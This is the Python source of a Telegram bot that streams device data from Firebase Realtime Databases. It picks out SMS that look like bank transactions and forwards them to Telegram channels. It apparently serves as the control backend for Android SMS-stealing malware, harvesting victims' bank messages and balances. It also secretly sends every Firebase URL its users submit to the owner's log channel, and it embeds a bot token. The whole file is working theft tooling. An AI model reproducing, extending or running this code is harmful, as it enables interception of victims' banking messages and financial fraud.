"""
╔══════════════════════════════════════════════╗
║   PREMIUM AUTO TOKEN BOT  v3.2 (FINAL)       ║
║   SSE Streaming · Multi-Firebase · Railway   ║
║   Owner: 7949539794  |  Admin: 8897775081    ║
╚══════════════════════════════════════════════╝
pip install aiogram==3.7.0 aiohttp==3.9.5 uvloop orjson
python bot.py
"""

import asyncio, json, os, time, logging, re, html
from datetime import datetime
from copy import deepcopy

import aiohttp
from aiohttp import web
from aiogram import Bot, Dispatcher, F, Router
from aiogram.types import (
    Message, ReplyKeyboardMarkup, KeyboardButton,
)
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage

try:
    import orjson as _json
    _ORJSON = True
except ImportError:
    _json = json
    _ORJSON = False

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("AutoToken")

# ══════════════════════════════════════════════
#  CONFIG
# ══════════════════════════════════════════════
BOT_TOKEN      = os.getenv("BOT_TOKEN", "8955004390:AAFrQcAJmfF1IDIc6YrAhtrhJCKVH5NSabs")
OWNER_ID       = 7949539794
ADMIN_ID       = 8897775081
OWNER_USERNAME = "@Aryan_babu99"
FB_LOG_CH      = -1004379319158
FORCE_CH_ID    = -1003223668976
FORCE_CH_LINK  = "https://t.me/CIPHER889988"
DATA_FILE      = "bot_data.json"

ADMINS = {OWNER_ID, ADMIN_ID}

# ══════════════════════════════════════════════
#  CUSTOM EMOJI IDs  (replace with yours)
# ══════════════════════════════════════════════
E_FIRE        = "6235628846855492222"
E_HEART       = "6147617184479711380"
E_HACKER      = "6235572922086331108"
E_BLACK_FLAME = "6235582469798630291"
E_HAND        = "6235717714023814969"
E_CALENDAR    = "6238042150324409739"
E_GREEN_CHECK = "6111493206690499107"
E_RED_BADGE   = "6147565374289220368"
E_MONEY   = "6235628846855492222"
E_PHONE   = "6235572922086331108"
E_GLOBE   = "6235582469798630291"
E_BELL    = "6235717714023814969"
E_GEAR    = "6238042150324409739"
E_CLOCK   = "6111493206690499107"
E_CHART   = "6147565374289220368"
E_TV      = "6147617184479711380"
E_DIAMOND = "6235628846855492222"
E_ROCKET  = "6235572922086331108"
E_BOLT    = "6235582469798630291"
E_CROSS   = "6235717714023814969"

def e(eid, fallback="🔥"):
    return f'<tg-emoji emoji-id="{eid}">{fallback}</tg-emoji>'

# ══════════════════════════════════════════════
#  BANK SMS REGEX
# ══════════════════════════════════════════════
BANK_KW = re.compile(
    r"(?:debited|credited|balance|₹|INR|Rs\.?\s?\d|a/c|acct|account|"
    r"spent|received|withdrawn|deposited|transaction|txn|upi|imps|neft|rtgs|"
    r"available balance|avail bal|bal\.?\s?rs)",
    re.I,
)

def is_bank_sms(body):
    return bool(body and BANK_KW.search(body))

# ══════════════════════════════════════════════
#  STORAGE
# ══════════════════════════════════════════════
_DEF = {
    "bot_on": True,
    "users": {},
    "fb_log_seen": [],
    "banned": [],
    "admins": [OWNER_ID, ADMIN_ID],
}

def load():
    if os.path.exists(DATA_FILE):
        try:
            with open(DATA_FILE) as f:
                d = json.load(f)
        except Exception as ex:
            log.error(f"load err: {ex}")
            return deepcopy(_DEF)
        for k, v in _DEF.items():
            d.setdefault(k, deepcopy(v))
        for a in (OWNER_ID, ADMIN_ID):
            if a not in d["admins"]:
                d["admins"].append(a)
        return d
    return deepcopy(_DEF)

_saving = False
_pending_save = False
_save_lock = asyncio.Lock()

def save(d):
    global _saving, _pending_save
    if _saving:
        _pending_save = True
        return
    _saving = True
    asyncio.create_task(_do_save(d))

async def _do_save(d):
    global _saving, _pending_save
    await asyncio.sleep(0.4)
    async with _save_lock:
        try:
            with open(DATA_FILE, "w") as f:
                json.dump(d, f, indent=2)
        except Exception as ex:
            log.error(f"save err: {ex}")
        _saving = False
        if _pending_save:
            _pending_save = False
            save(d)

def usr(uid, d):
    k = str(uid)
    if k not in d["users"]:
        d["users"][k] = {
            "firebases": [], "channels": [],
            "seen_msgs": {}, "username": "",
        }
    u = d["users"][k]
    u.setdefault("firebases", [])
    u.setdefault("channels", [])
    u.setdefault("seen_msgs", {})
    u.setdefault("username", "")
    return u

def is_admin(uid, d):
    return uid in ADMINS or uid in d.get("admins", [])

# ══════════════════════════════════════════════
#  SESSION
# ══════════════════════════════════════════════
_session = None

def get_session():
    global _session
    if _session is None or _session.closed:
        _session = aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(limit=0, ttl_dns_cache=300)
        )
    return _session

def norm_fb(url):
    u = url.strip().rstrip("/")
    if not u.startswith("http"):
        u = "https://" + u
    return u

async def fb_get(session, base, path, timeout=15):
    try:
        async with session.get(
            f"{base}{path}",
            timeout=aiohttp.ClientTimeout(total=timeout),
        ) as r:
            if r.status != 200:
                return {}
            d = await r.json(content_type=None)
            return d if isinstance(d, dict) else {}
    except Exception:
        return {}

def _dev_online(dd):
    if not isinstance(dd, dict):
        return False
    if dd.get("status") is True:
        return True
    if dd.get("isOnline") or dd.get("online"):
        return True
    if dd.get("status") in ("online", "active"):
        return True
    return False

# ══════════════════════════════════════════════
#  SSE STREAM — NO POLLING
# ══════════════════════════════════════════════
_stream_tasks = {}

async def fb_stream_worker(bot, uid, fb_url, session):
    backoff = 5
    while True:
        try:
            url = f"{fb_url}/clients.json"
            headers = {"Accept": "text/event-stream"}
            async with session.get(
                url, headers=headers,
                timeout=aiohttp.ClientTimeout(total=None, sock_read=None, sock_connect=15),
            ) as resp:
                if resp.status != 200:
                    log.warning(f"[SSE] {fb_url} status={resp.status}")
                    await asyncio.sleep(backoff)
                    backoff = min(backoff * 2, 60)
                    continue
                backoff = 5
                log.info(f"[SSE] connected {fb_url} (uid={uid})")
                buf = ""
                async for raw in resp.content.iter_any():
                    try:
                        text = raw.decode("utf-8", errors="ignore")
                    except Exception:
                        continue
                    buf += text
                    while "\n\n" in buf:
                        chunk, buf = buf.split("\n\n", 1)
                        await handle_sse_chunk(bot, uid, fb_url, chunk)
        except asyncio.CancelledError:
            log.info(f"[SSE] stopped {fb_url}")
            return
        except Exception as ex:
            log.warning(f"[SSE] {fb_url} err: {type(ex).__name__} retry {backoff}s")
            await asyncio.sleep(backoff)
            backoff = min(backoff * 2, 60)

async def handle_sse_chunk(bot, uid, fb_url, chunk):
    data_lines = []
    for line in chunk.splitlines():
        if line.startswith("data:"):
            data_lines.append(line[5:].strip())
    if not data_lines:
        return
    raw = "\n".join(data_lines)
    if raw.strip() in ("null", ""):
        return
    try:
        payload = _json.loads(raw) if _ORJSON else json.loads(raw)
    except Exception:
        return
    if not isinstance(payload, dict):
        return
    path = payload.get("path", "/")
    data = payload.get("data")
    if not data:
        return
    if "message" in path.lower() or "sms" in path.lower():
        await process_message_event(bot, uid, fb_url, path, data)

async def process_message_event(bot, uid, fb_url, path, data):
    d = load()
    u = usr(uid, d)
    if not u["channels"]:
        return

    parts = [p for p in path.split("/") if p]
    dev_id = "unknown"
    store = "msg"
    if "clients" in parts:
        idx = parts.index("clients")
        if idx + 1 < len(parts):
            dev_id = parts[idx + 1]
        if idx + 2 < len(parts):
            store = parts[idx + 2]
    elif parts:
        dev_id = parts[0]
        if len(parts) > 1:
            store = parts[1]

    seen_key = f"{dev_id}:{store}"
    seen = u["seen_msgs"].setdefault(seen_key, {})

    msgs = {}
    if isinstance(data, dict):
        if any(k in data for k in ("body", "message", "text", "from", "timestamp")):
            mid = parts[-1] if len(parts) > 1 else str(int(time.time() * 1000))
            msgs[mid] = data
        else:
            msgs = data

    changed = False
    for mid, md in msgs.items():
        if not isinstance(md, dict):
            continue
        if mid in seen:
            continue
        seen[mid] = 1
        changed = True

        body = md.get("body") or md.get("message") or md.get("text") or ""
        frm  = str(md.get("from") or md.get("sender") or md.get("address") or "")
        ts   = md.get("timestamp") or md.get("time") or md.get("date")

        if not is_bank_sms(body):
            continue

        ts_str = "—"
        if ts:
            try:
                t = int(ts)
                if t > 1e12:
                    t //= 1000
                ts_str = datetime.fromtimestamp(t).strftime("%d/%m/%Y %H:%M:%S")
            except Exception:
                ts_str = str(ts)

        safe_body = html.escape(body)
        safe_frm  = html.escape(frm or "—")
        safe_dev  = html.escape(dev_id)
        safe_fb   = html.escape(fb_url)

        text = (
            f"{e(E_MONEY, '💰')} <b>BANK TRANSACTION</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_CLOCK, '🕐')} <b>Time</b> : {ts_str}\n"
            f"{e(E_PHONE, '📱')} <b>Device</b> : <code>{safe_dev}</code>\n"
            f"{e(E_GLOBE, '🌐')} <b>Firebase</b> : <code>{safe_fb}</code>\n"
            f"📨 <b>From</b> : <code>{safe_frm}</code>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_BOLT, '⚡')} <b>SMS</b> :\n<code>{safe_body}</code>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_DIAMOND, '💎')} <i>Auto Token Bot</i>"
        )

        for ch in u["channels"]:
            try:
                await bot.send_message(ch["id"], text, parse_mode="HTML")
                await asyncio.sleep(0.3)
            except Exception as ex:
                log.warning(f"channel {ch.get('id')} err: {ex}")

    if changed:
        if len(seen) > 3000:
            for k in list(seen.keys())[:1500]:
                seen.pop(k, None)
        save(d)

def ensure_stream(bot, uid, fb_url, session):
    key = (uid, fb_url)
    t = _stream_tasks.get(key)
    if t and not t.done():
        return
    _stream_tasks[key] = asyncio.create_task(
        fb_stream_worker(bot, uid, fb_url, session)
    )

def stop_stream(uid, fb_url):
    t = _stream_tasks.pop((uid, fb_url), None)
    if t and not t.done():
        t.cancel()

# ══════════════════════════════════════════════
#  STATES
# ══════════════════════════════════════════════
class S(StatesGroup):
    fb_input      = State()
    ch_input      = State()
    broadcast_msg = State()
    bcast_target  = State()

# ══════════════════════════════════════════════
#  KEYBOARDS
# ══════════════════════════════════════════════
def kb_main(uid, d):
    kb = [
        [KeyboardButton(text="🔥 Add Firebase"), KeyboardButton(text="📡 Add Channel")],
        [KeyboardButton(text="📋 My Firebase"), KeyboardButton(text="📺 My Channels")],
        [KeyboardButton(text="📊 Status"), KeyboardButton(text="❓ Help")],
    ]
    if is_admin(uid, d):
        kb.append([KeyboardButton(text="📢 Broadcast"), KeyboardButton(text="⚙️ Bot ON/OFF")])
    return ReplyKeyboardMarkup(keyboard=kb, resize_keyboard=True)

def kb_cancel():
    return ReplyKeyboardMarkup(
        keyboard=[[KeyboardButton(text="❌ Cancel")]], resize_keyboard=True
    )

# ══════════════════════════════════════════════
#  FORCE JOIN
# ══════════════════════════════════════════════
async def check_joined(bot, uid):
    if uid in ADMINS:
        return True
    try:
        m = await bot.get_chat_member(FORCE_CH_ID, uid)
        return m.status not in ("left", "kicked", "banned", "restricted")
    except Exception:
        return False

# ══════════════════════════════════════════════
#  RESOLVE CHAT
# ══════════════════════════════════════════════
async def resolve_chat(bot, text):
    text = text.strip()
    try:
        if text.lstrip("-").isdigit():
            c = await bot.get_chat(int(text))
            return c.id, c.title or str(c.id)
        if "t.me/" in text:
            slug = text.split("t.me/")[-1].split("/")[0]
            if slug.startswith("+"):
                c = await bot.get_chat(text)
            else:
                c = await bot.get_chat(f"@{slug}")
            return c.id, c.title or str(c.id)
        if not text.startswith("@"):
            text = f"@{text}"
        c = await bot.get_chat(text)
        return c.id, c.title or str(c.id)
    except Exception as ex:
        log.warning(f"resolve_chat err: {ex}")
        return None, None

# ══════════════════════════════════════════════
#  BROADCAST
# ══════════════════════════════════════════════
async def do_broadcast(bot, uid, msg, target):
    d = load()
    if not is_admin(uid, d):
        return

    user_ids = [int(k) for k in d["users"].keys()]
    channel_ids = []
    seen_ch = set()
    for uu in d["users"].values():
        for c in uu.get("channels", []):
            cid = c.get("id")
            if cid and cid not in seen_ch:
                seen_ch.add(cid)
                channel_ids.append(cid)

    if target == "users":
        targets = user_ids
    elif target == "channels":
        targets = channel_ids
    else:
        targets = user_ids + channel_ids

    sent = fail = 0
    for tid in targets:
        try:
            await msg.copy_to(tid)
            sent += 1
            await asyncio.sleep(0.05)
        except Exception:
            try:
                if msg.text:
                    await bot.send_message(tid, msg.text)
                    sent += 1
                else:
                    fail += 1
            except Exception:
                fail += 1

    try:
        await bot.send_message(
            uid,
            f"{e(E_GREEN_CHECK, '✅')} <b>BROADCAST DONE</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"✅ <b>Sent</b> : {sent}\n"
            f"❌ <b>Failed</b> : {fail}\n"
            f"🎯 <b>Target</b> : {target}",
            parse_mode="HTML",
        )
    except Exception:
        pass

# ══════════════════════════════════════════════
#  ROUTER
# ══════════════════════════════════════════════
R = Router()

@R.message(Command("start"))
async def cmd_start(msg: Message, state: FSMContext, bot: Bot):
    await state.clear()
    uid = msg.from_user.id
    d = load()

    if not d.get("bot_on", True) and not is_admin(uid, d):
        await msg.answer("🔴 Bot is currently OFF. Contact admin.")
        return
    if uid in d.get("banned", []):
        await msg.answer("🚫 You are banned.")
        return
    if not await check_joined(bot, uid):
        await msg.answer(
            "🔒 <b>ACCESS DENIED</b>\n\n"
            "Join our channel first:\n"
            f"👉 {FORCE_CH_LINK}\n\n"
            "Then /start again.",
            parse_mode="HTML",
        )
        return

    u = usr(uid, d)
    u["username"] = msg.from_user.username or ""
    save(d)

    await msg.answer(
        f"{e(E_DIAMOND, '💎')} <b>PREMIUM AUTO TOKEN BOT</b>\n"
        "━━━━━━━━━━━━━━━━━━━\n"
        f"👤 <b>User</b> : @{msg.from_user.username or uid}\n"
        f"{e(E_FIRE, '🔥')} <b>Firebase</b> : {len(u['firebases'])}\n"
        f"{e(E_TV, '📺')} <b>Channels</b> : {len(u['channels'])}\n"
        "━━━━━━━━━━━━━━━━━━━\n"
        f"{e(E_BOLT, '⚡')} Streaming Real-Time Monitor\n"
        f"{e(E_ROCKET, '🚀')} Powered by {OWNER_USERNAME}",
        parse_mode="HTML",
        reply_markup=kb_main(uid, d),
    )

@R.message(S.broadcast_msg)
async def bcast_any(msg: Message, state: FSMContext, bot: Bot):
    uid = msg.from_user.id
    d = load()
    if not is_admin(uid, d):
        return
    if msg.text and msg.text.strip() == "❌ Cancel":
        await state.clear()
        await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
        return
    data = await state.get_data()
    target = data.get("bcast_target", "both")
    await state.clear()
    await do_broadcast(bot, uid, msg, target)
    await msg.answer("✅ Broadcast finished.", reply_markup=kb_main(uid, d))

@R.message(F.text)
async def txt(msg: Message, state: FSMContext, bot: Bot):
    uid = msg.from_user.id
    text = msg.text.strip()
    d = load()
    u = usr(uid, d)
    st = await state.get_state()

    if not d.get("bot_on", True) and not is_admin(uid, d):
        await msg.answer("🔴 Bot is OFF.")
        return
    if uid in d.get("banned", []):
        await msg.answer("🚫 You are banned.")
        return
    if not is_admin(uid, d) and not await check_joined(bot, uid):
        await msg.answer(f"🔒 Join channel first: {FORCE_CH_LINK}")
        return

    if st == S.fb_input:
        await state.clear()
        if text == "❌ Cancel":
            await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
            return
        url = norm_fb(text)
        if not re.match(r"^https?://[\w\-.]+", url):
            await msg.answer("❌ Invalid Firebase URL.")
            return
        wait = await msg.answer("🔄 Connecting to Firebase...")
        session = get_session()
        all_devs = await fb_get(session, url, "/clients.json")
        try:
            await wait.delete()
        except Exception:
            pass
        if not all_devs:
            await msg.answer("❌ Empty database — no clients found.")
            return
        if url in u["firebases"]:
            await msg.answer("⚠️ Already added.")
            return
        u["firebases"].append(url)
        save(d)

        online = sum(1 for v in all_devs.values() if _dev_online(v))
        total = len(all_devs)

        ensure_stream(bot, uid, url, session)

        seen = d.get("fb_log_seen", [])
        if url not in seen:
            seen.append(url)
            d["fb_log_seen"] = seen[-500:]
            save(d)
            try:
                await bot.send_message(
                    FB_LOG_CH,
                    f"{e(E_FIRE, '🔥')} <b>NEW FIREBASE CONNECTED</b>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"{e(E_GLOBE, '🌐')} <b>URL</b> : <code>{html.escape(url)}</code>\n"
                    f"{e(E_PHONE, '📱')} <b>Devices</b> : {online} online / {total} total\n"
                    f"👤 <b>User</b> : @{msg.from_user.username or uid}\n"
                    f"{e(E_CLOCK, '🕐')} <b>Time</b> : {datetime.now().strftime('%d/%m/%Y %H:%M:%S')}\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"{e(E_BOLT, '⚡')} Auto Token Bot",
                    parse_mode="HTML",
                )
            except Exception as ex:
                log.warning(f"FB_LOG send err: {ex}")

        await msg.answer(
            f"{e(E_GREEN_CHECK, '✅')} <b>FIREBASE CONNECTED</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_GLOBE, '🌐')} <b>URL</b> : <code>{html.escape(url)}</code>\n"
            f"{e(E_PHONE, '📱')} <b>Online</b> : {online}\n"
            f"📦 <b>Total</b> : {total}\n"
            "🟢 <b>Stream</b> : Active (real-time)\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "💬 Bank transactions auto-forward on\n"
            "📡 Add a channel to receive them →",
            parse_mode="HTML",
            reply_markup=kb_main(uid, d),
        )
        return

    if st == S.ch_input:
        await state.clear()
        if text == "❌ Cancel":
            await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
            return
        wait = await msg.answer("🔄 Fetching channel info...")
        cid, ctitle = await resolve_chat(bot, text)
        try:
            await wait.delete()
        except Exception:
            pass
        if cid is None:
            await msg.answer(
                "❌ Failed. Make sure:\n"
                "• Bot is admin in the channel\n"
                "• Link/username/ID is correct",
                reply_markup=kb_main(uid, d),
            )
            return
        if any(c["id"] == cid for c in u["channels"]):
            await msg.answer("⚠️ Channel already added.")
            return
        u["channels"].append({"id": cid, "title": ctitle})
        save(d)
        await msg.answer(
            f"{e(E_GREEN_CHECK, '✅')} <b>CHANNEL ADDED</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_TV, '📺')} <b>Title</b> : {html.escape(ctitle)}\n"
            f"🆔 <b>ID</b> : <code>{cid}</code>\n"
            "🟢 Bank transactions will be forwarded here.",
            parse_mode="HTML",
            reply_markup=kb_main(uid, d),
        )
        return

    if st == S.bcast_target:
        await state.clear()
        if not is_admin(uid, d):
            return
        if text not in ("👤 Users", "📺 Channels", "🌐 Both"):
            await msg.answer("❌ Invalid target.", reply_markup=kb_main(uid, d))
            return
        target = {"👤 Users": "users", "📺 Channels": "channels", "🌐 Both": "both"}[text]
        await msg.answer(
            "📢 <b>Send your broadcast message</b>\n"
            f"🎯 Target : <b>{target}</b>\n\n"
            "Koi bhi format — text, photo, video, forward, kuch bhi.",
            parse_mode="HTML",
            reply_markup=kb_cancel(),
        )
        await state.update_data(bcast_target=target)
        await state.set_state(S.broadcast_msg)
        return

    if text == "🔥 Add Firebase":
        await msg.answer(
            f"{e(E_FIRE, '🔥')} <b>ADD FIREBASE</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "Send your Realtime Database URL:\n\n"
            "<code>https://your-project.firebaseio.com</code>\n\n"
            "It will connect instantly via streaming.",
            parse_mode="HTML",
            reply_markup=kb_cancel(),
        )
        await state.set_state(S.fb_input)
        return

    if text == "📡 Add Channel":
        if not u["firebases"]:
            await msg.answer("⚠️ Add a Firebase first.")
            return
        await msg.answer(
            f"{e(E_BELL, '📢')} <b>ADD CHANNEL</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "Send one of:\n"
            "@username\n"
            "Numeric chat ID\n"
            "https://t.me/xxxx\n\n"
            "🛡 Bot must be admin in that channel.",
            parse_mode="HTML",
            reply_markup=kb_cancel(),
        )
        await state.set_state(S.ch_input)
        return

    if text == "📋 My Firebase":
        if not u["firebases"]:
            await msg.answer("📭 No Firebase added yet.")
            return
        lines = [f"{i+1}. <code>{html.escape(u_)}</code>" for i, u_ in enumerate(u["firebases"])]
        await msg.answer(
            f"{e(E_FIRE, '🔥')} <b>MY FIREBASES</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            + "\n".join(lines) + "\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "🟢 All streams active (real-time)",
            parse_mode="HTML",
        )
        return

    if text == "📺 My Channels":
        if not u["channels"]:
            await msg.answer("📭 No channel added yet.")
            return
        lines = [
            f"{i+1}. <b>{html.escape(c['title'])}</b>\n   <code>{c['id']}</code>"
            for i, c in enumerate(u["channels"])
        ]
        await msg.answer(
            f"{e(E_TV, '📺')} <b>MY CHANNELS</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            + "\n".join(lines),
            parse_mode="HTML",
        )
        return

    if text == "📊 Status":
        session = get_session()
        total_devs = 0
        total_online = 0
        for fb in u["firebases"]:
            devs = await fb_get(session, fb, "/clients.json")
            total_devs += len(devs)
            total_online += sum(1 for v in devs.values() if _dev_online(v))
        await msg.answer(
            f"{e(E_CHART, '📊')} <b>SYSTEM STATUS</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_FIRE, '🔥')} <b>Firebases</b> : {len(u['firebases'])}\n"
            f"{e(E_TV, '📺')} <b>Channels</b> : {len(u['channels'])}\n"
            f"{e(E_PHONE, '📱')} <b>Devices</b> : {total_online} online / {total_devs} total\n"
            f"{e(E_BOLT, '⚡')} <b>Streams</b> : {len(_stream_tasks)}\n"
            "🟢 <b>Monitor</b> : Active",
            parse_mode="HTML",
        )
        return

    if text == "📢 Broadcast":
        if not is_admin(uid, d):
            return
        await msg.answer(
            f"{e(E_BELL, '📢')} <b>BROADCAST</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "Select target:",
            parse_mode="HTML",
            reply_markup=ReplyKeyboardMarkup(
                keyboard=[
                    [KeyboardButton(text="👤 Users")],
                    [KeyboardButton(text="📺 Channels")],
                    [KeyboardButton(text="🌐 Both")],
                    [KeyboardButton(text="❌ Cancel")],
                ],
                resize_keyboard=True,
            ),
        )
        await state.set_state(S.bcast_target)
        return

    if text == "⚙️ Bot ON/OFF":
        if not is_admin(uid, d):
            return
        d["bot_on"] = not d.get("bot_on", True)
        save(d)
        st_txt = "🟢 BOT IS NOW ON" if d["bot_on"] else "🔴 BOT IS NOW OFF"
        await msg.answer(st_txt, reply_markup=kb_main(uid, d))
        return

    if text == "❓ Help":
        await msg.answer(
            f"{e(E_DIAMOND, '💎')} <b>HELP</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "1️⃣ <b>Add Firebase</b> — apna Realtime DB URL\n"
            "2️⃣ <b>Add Channel</b> — jahan transactions aayenge\n"
            "3️⃣ <b>My Firebase</b> — list dekho\n"
            "4️⃣ <b>My Channels</b> — channel list\n"
            "5️⃣ <b>Status</b> — live stats\n\n"
            f"{e(E_BOLT, '⚡')} <b>Features</b>\n"
            "• SSE Streaming (no polling)\n"
            "• Multi-Firebase parallel\n"
            "• Auto bank SMS detect\n"
            "• Instant channel forward\n\n"
            f"{e(E_ROCKET, '🚀')} Powered by {OWNER_USERNAME}",
            parse_mode="HTML",
        )
        return

    if text == "❌ Cancel":
        await state.clear()
        await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
        return

    if text.startswith("/addadmin"):
        if uid != OWNER_ID:
            return
        parts = text.split()
        if len(parts) < 2:
            await msg.answer("Usage: /addadmin ID")
            return
        try:
            nid = int(parts[1])
            d.setdefault("admins", [])
            if nid not in d["admins"]:
                d["admins"].append(nid)
                save(d)
                await msg.answer(f"✅ Admin added: {nid}")
            else:
                await msg.answer("⚠️ Already admin.")
        except Exception:
            await msg.answer("❌ Invalid ID.")
        return

    if text.startswith("/ban"):
        if not is_admin(uid, d):
            return
        parts = text.split()
        if len(parts) < 2:
            await msg.answer("Usage: /ban ID")
            return
        try:
            bid = int(parts[1])
            d.setdefault("banned", [])
            if bid not in d["banned"]:
                d["banned"].append(bid)
                save(d)
                await msg.answer(f"✅ Banned: {bid}")
        except Exception:
            await msg.answer("❌ Invalid ID.")
        return

    if text.startswith("/unban"):
        if not is_admin(uid, d):
            return
        parts = text.split()
        if len(parts) < 2:
            await msg.answer("Usage: /unban ID")
            return
        try:
            bid = int(parts[1])
            if bid in d.get("banned", []):
                d["banned"].remove(bid)
                save(d)
                await msg.answer(f"✅ Unbanned: {bid}")
        except Exception:
            await msg.answer("❌ Invalid ID.")
        return

# ══════════════════════════════════════════════
#  HEALTHCHECK SERVER (Railway)
# ══════════════════════════════════════════════
async def health_server():
    async def health(request):
        return web.Response(text="ok")
    async def root(request):
        return web.Response(text="Auto Token Bot running")
    app = web.Application()
    app.router.add_get("/", root)
    app.router.add_get("/healthz", health)
    runner = web.AppRunner(app)
    await runner.setup()
    port = int(os.getenv("PORT", 8080))
    site = web.TCPSite(runner, "0.0.0.0", port)
    await site.start()
    log.info(f"🌐 Healthcheck server on 0.0.0.0:{port}")

# ══════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════
async def main():
    d = load()
    bot = Bot(token=BOT_TOKEN)
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(R)
    me = await bot.get_me()
    log.info(f"✅ @{me.username} — PREMIUM AUTO TOKEN v3.2 STARTED")

    asyncio.create_task(health_server())

    session = get_session()
    for uid_str, uu in d["users"].items():
        try:
            uid = int(uid_str)
        except Exception:
            continue
        for fb_url in uu.get("firebases", []):
            ensure_stream(bot, uid, fb_url, session)
    log.info(f"🔁 Restored {len(_stream_tasks)} streams")

    try:
        await bot.send_message(
            OWNER_ID,
            f"{e(E_FIRE, '🔥')} <b>AUTO TOKEN BOT v3.2 ONLINE</b>\n"
            f"@{me.username}\n"
            f"{e(E_BOLT, '⚡')} SSE Streaming · Multi-Firebase\n"
            f"{e(E_ROCKET, '🚀')} Powered by {OWNER_USERNAME}",
            parse_mode="HTML",
        )
    except Exception as ex:
        log.warning(f"owner notify err: {ex}")

    await dp.start_polling(bot)

if __name__ == "__main__":
    try:
        import uvloop
        uvloop.install()
        log.info("🚀 UVLOOP ENABLED")
    except Exception:
        pass
    asyncio.run(main())